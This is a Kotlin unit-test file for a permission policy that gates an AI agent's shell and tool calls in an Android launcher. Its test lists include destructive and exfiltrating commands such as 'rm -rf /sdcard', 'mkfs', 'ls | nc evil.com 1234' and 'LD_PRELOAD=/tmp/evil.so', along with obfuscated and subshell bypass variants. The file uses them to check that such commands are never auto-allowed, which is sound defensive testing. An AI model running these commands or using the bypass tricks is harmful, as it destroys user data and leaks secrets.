package dev.draco.launcher.agent

import dev.draco.launcher.agent.acp.AcpEvent
import dev.draco.launcher.agent.acp.PermissionOption
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.put
import kotlinx.serialization.json.putJsonObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class PermissionPolicyTest {
    private val defaultOptions = listOf(
        PermissionOption(optionId = "allow_once", name = "Allow once", kind = "allow_once"),
        PermissionOption(optionId = "allow_always", name = "Always allow", kind = "allow_always"),
        PermissionOption(optionId = "reject_once", name = "Deny", kind = "reject_once"),
    )

    private fun phoneShellReq(
        command: String,
        options: List<PermissionOption> = defaultOptions,
    ): AcpEvent.PermissionRequest = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(1),
        toolCall = AcpEvent.ToolCall(
            id = "tc1",
            title = "call_mcp_tool",
            kind = "other",
            status = "pending",
            rawInput = buildJsonObject {
                put("ToolName", "phone_shell")
                putJsonObject("Arguments") {
                    put("command", command)
                }
            },
        ),
        options = options,
    )

    private fun runCommandReq(
        commandLine: String,
        options: List<PermissionOption> = defaultOptions,
    ): AcpEvent.PermissionRequest = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(2),
        toolCall = AcpEvent.ToolCall(
            id = "tc2",
            title = "run_command",
            kind = "other",
            status = "pending",
            rawInput = buildJsonObject {
                put("CommandLine", commandLine)
            },
        ),
        options = options,
    )

    private fun rawCommandReq(
        command: String,
        kind: String = "execute",
        title: String = "Run command",
        options: List<PermissionOption> = defaultOptions,
    ): AcpEvent.PermissionRequest = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(3),
        toolCall = AcpEvent.ToolCall(
            id = "tc3",
            title = title,
            kind = kind,
            status = "pending",
            rawInput = buildJsonObject {
                put("command", command)
            },
        ),
        options = options,
    )

    private fun toolReq(
        kind: String,
        title: String,
        rawInput: JsonElement? = null,
        options: List<PermissionOption> = defaultOptions,
    ): AcpEvent.PermissionRequest = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(4),
        toolCall = AcpEvent.ToolCall(
            id = "tc4",
            title = title,
            kind = kind,
            status = "pending",
            rawInput = rawInput,
        ),
        options = options,
    )

    @Test
    fun rmIsAlwaysAsk() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("rm -rf ~/storage/shared/x"),
            emptySet(),
        )
        assertEquals(PolicyDecision.AlwaysAsk, decision)
    }

    @Test
    fun rishIsAlwaysAsk() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("rish -c 'svc wifi disable'"),
            emptySet(),
        )
        assertEquals(PolicyDecision.AlwaysAsk, decision)
    }

    @Test
    fun riskyInsideBashC() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("""bash -c "echo hi && pm uninstall x""""),
            emptySet(),
        )
        assertEquals(PolicyDecision.AlwaysAsk, decision)
    }

    @Test
    fun allowedProgramAutoAllows() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("termux-battery-status"),
            setOf("prog:termux-battery-status"),
        )
        assertEquals(PolicyDecision.AutoAllow("allow_once"), decision)
    }

    @Test
    fun allowedProgramDoesNotCoverOthers() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("termux-sms-send -n 1 hi"),
            setOf("prog:termux-battery-status"),
        )
        assertEquals(PolicyDecision.AlwaysAsk, decision)
    }

    @Test
    fun unknownShellAsksWithProgramKey() {
        val decision = PermissionPolicy.decide(
            phoneShellReq("fd -i report ~/storage/shared"),
            emptySet(),
        )
        assertEquals(PolicyDecision.Ask("prog:fd"), decision)
    }

    @Test
    fun readToolAlwaysAllowable() {
        val req = toolReq(kind = "read", title = "read_file")
        assertEquals(PolicyDecision.Ask("tool:read_file"), PermissionPolicy.decide(req, emptySet()))
        assertEquals(
            PolicyDecision.AutoAllow("allow_once"),
            PermissionPolicy.decide(req, setOf("tool:read_file")),
        )
    }

    @Test
    fun editAsksWithoutAlways() {
        val req = toolReq(kind = "edit", title = "write_file")
        assertEquals(PolicyDecision.Ask(null), PermissionPolicy.decide(req, setOf("tool:write_file")))
    }

    @Test
    fun envPrefixStripped() {
        assertEquals("termux-torch", PermissionPolicy.programOf("FOO=1 termux-torch on"))
        assertEquals("termux-torch", PermissionPolicy.programOf("""FOO="a b" sudo termux-torch on"""))
        assertEquals("termux-torch", PermissionPolicy.programOf("sudo -u root termux-torch on"))
        assertNull(PermissionPolicy.programOf("   "))
        assertNull(PermissionPolicy.programOf("FOO=1"))
    }

    @Test
    fun shellCommandOfExtractsSupportedShapes() {
        assertEquals("ls -la", PermissionPolicy.shellCommandOf(rawCommandReq("ls -la")))
        assertEquals("df -h", PermissionPolicy.shellCommandOf(phoneShellReq("df -h")))
        assertEquals("fd resume /sdcard", PermissionPolicy.shellCommandOf(runCommandReq("fd resume /sdcard")))
        assertNull(
            PermissionPolicy.shellCommandOf(
                toolReq(
                    kind = "other",
                    title = "call_mcp_tool",
                    rawInput = buildJsonObject {
                        put("ToolName", "find_files")
                        putJsonObject("Arguments") { put("query", "a.pdf") }
                    },
                ),
            ),
        )
    }

    @Test
    fun allRiskyCommandsAndPathsAlwaysAsk() {
        val riskyCommands = listOf(
            "/system/bin/rm -rf /sdcard",
            "'rm' -rf /sdcard",
            """r\m -rf /sdcard""",
            """r"m" -rf /sdcard""",
            "(rm -rf /sdcard)",
            "echo hi | rm -rf /sdcard",
            "ls && pm clear com.example",
            "echo $(rm -rf /sdcard)",
            """echo "$(pm uninstall x)"""",
            "echo `reboot`",
            "sh -c 'echo hi && settings put global airplane_mode_on 1'",
            """env FOO=1 /bin/sh -c 'bash -c "/system/bin/am start -a x"'""",
            "svc wifi disable",
            "cmd package list packages",
            "dd if=/dev/zero of=/sdcard/x",
            "mkfs /dev/block/sda",
            "mkfs.ext4 /dev/block/sda",
            "shutdown -h now",
            "/data/data/com.termux/files/usr/bin/termux-telephony-call 123",
            "echo x > /dev/sda",
            "ls 2>/dev/null",
            "sh -c 'echo x >/dev/kmsg'",
            "echo \$(echo \")\" && rm -rf /)",
        )
        for (cmd in riskyCommands) {
            assertEquals(
                "Expected AlwaysAsk for: $cmd",
                PolicyDecision.AlwaysAsk,
                PermissionPolicy.decide(runCommandReq(cmd), setOf("prog:echo", "prog:ls", "prog:sh", "prog:bash", "prog:rm")),
            )
        }
    }

    @Test
    fun wholeWordsDoNotMatchSubstrings() {
        val req = phoneShellReq("fd -i firmware_alarm ~/storage/shared/settings_backup")
        assertEquals(PolicyDecision.Ask("prog:fd"), PermissionPolicy.decide(req, emptySet()))
        assertEquals(
            PolicyDecision.AutoAllow("allow_once"),
            PermissionPolicy.decide(req, setOf("prog:fd")),
        )
    }

    @Test
    fun allowedProgramCannotBypassViaPipesSubshellsRedirectsOrSudo() {
        val allow = setOf("prog:termux-battery-status", "prog:ls", "prog:bash", "prog:sh")
        val suspicious = listOf(
            "ls | nc evil.com 1234",
            "ls && curl http://evil.com",
            "ls; cat /sdcard/secret",
            "ls $(whoami)",
            """ls "$(id)"""",
            "ls `id`",
            "(ls)",
            "ls > /sdcard/out.txt",
            "sudo ls",
            "LD_PRELOAD=/tmp/evil.so ls",
            "PATH=/tmp/evil ls",
            "/sdcard/Download/ls",
            "./ls",
            "bash -c 'echo hi'",
            "sh -c 'echo hi'",
        )
        for (cmd in suspicious) {
            val decision = PermissionPolicy.decide(phoneShellReq(cmd), allow)
            assertFalse(
                "Must NOT AutoAllow suspicious command: $cmd (got $decision)",
                decision is PolicyDecision.AutoAllow,
            )
        }
    }

    @Test
    fun readOnlyMcpAndAcpKindsAllowlist() {
        val findFiles = toolReq(
            kind = "other",
            title = "call_mcp_tool",
            rawInput = buildJsonObject {
                put("ToolName", "find_files")
                putJsonObject("Arguments") { put("query", "resume") }
            },
        )
        assertEquals(PolicyDecision.Ask("tool:find_files"), PermissionPolicy.decide(findFiles, emptySet()))
        assertEquals(
            PolicyDecision.AutoAllow("allow_once"),
            PermissionPolicy.decide(findFiles, setOf("tool:find_files")),
        )

        val readText = toolReq(
            kind = "other",
            title = "call_mcp_tool",
            rawInput = buildJsonObject {
                put("ToolName", "read_file_text")
                putJsonObject("Arguments") { put("path", "/sdcard/a.txt") }
            },
        )
        assertEquals(
            PolicyDecision.AutoAllow("allow_once"),
            PermissionPolicy.decide(readText, setOf("tool:read_file_text")),
        )

        for (kind in listOf("read", "search", "think", "fetch")) {
            val req = toolReq(kind = kind, title = "tool_$kind")
            assertEquals(PolicyDecision.Ask("tool:tool_$kind"), PermissionPolicy.decide(req, emptySet()))
            assertEquals(
                PolicyDecision.AutoAllow("allow_once"),
                PermissionPolicy.decide(req, setOf("tool:tool_$kind")),
            )
        }
    }

    @Test
    fun missingAllowOptionNeverAutoAllows() {
        val rejectOnly = listOf(PermissionOption("reject_once", "Deny", "reject_once"))
        val shellDecision = PermissionPolicy.decide(
            phoneShellReq("termux-battery-status", options = rejectOnly),
            setOf("prog:termux-battery-status"),
        )
        assertTrue(shellDecision is PolicyDecision.Ask)

        val readDecision = PermissionPolicy.decide(
            toolReq(kind = "read", title = "read_file", options = rejectOnly),
            setOf("tool:read_file"),
        )
        assertTrue(readDecision is PolicyDecision.Ask)
    }

    @Test
    fun nonReadKindsAlwaysAskWithoutAlwaysAllow() {
        for (kind in listOf("edit", "delete", "move", "other")) {
            val req = toolReq(kind = kind, title = "mutate_$kind")
            assertEquals(
                PolicyDecision.Ask(null),
                PermissionPolicy.decide(req, setOf("tool:mutate_$kind")),
            )
        }
    }
}
